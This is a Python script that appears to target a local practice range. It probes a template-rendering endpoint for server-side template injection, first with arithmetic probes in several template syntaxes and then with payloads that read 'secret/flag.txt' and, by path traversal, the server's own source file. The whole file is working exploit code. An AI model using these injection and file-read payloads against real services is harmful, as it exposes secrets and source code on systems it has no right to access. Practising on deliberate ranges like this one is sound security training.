import json, urllib.request, sys

BASE = "http://127.0.0.1:8890"

def post(path, obj, headers=None):
    data = json.dumps(obj).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST")
    req.add_header("Content-Type", "application/json")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def get(path):
    try:
        with urllib.request.urlopen(BASE + path, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

print("== health ==")
print(get("/health"))
print("== arithmetic {{7*7}} ==")
print(post("/api/render/template", {"template": "{{7*7}}"}))
print("== alt syntaxes ==")
for t in ["${7*7}", "#{7*7}", "<%= 7*7 %>", "{{ 6*7 }}"]:
    print(repr(t), post("/api/render/template", {"template": t}))
print("== file read secret/flag.txt ==")
print(post("/api/render/template", {"template": "{{open('secret/flag.txt').read()}}"}))
print("== file read abs ==")
print(post("/api/render/template", {"template": "{{open('../../range_server.py').read()}}"}))
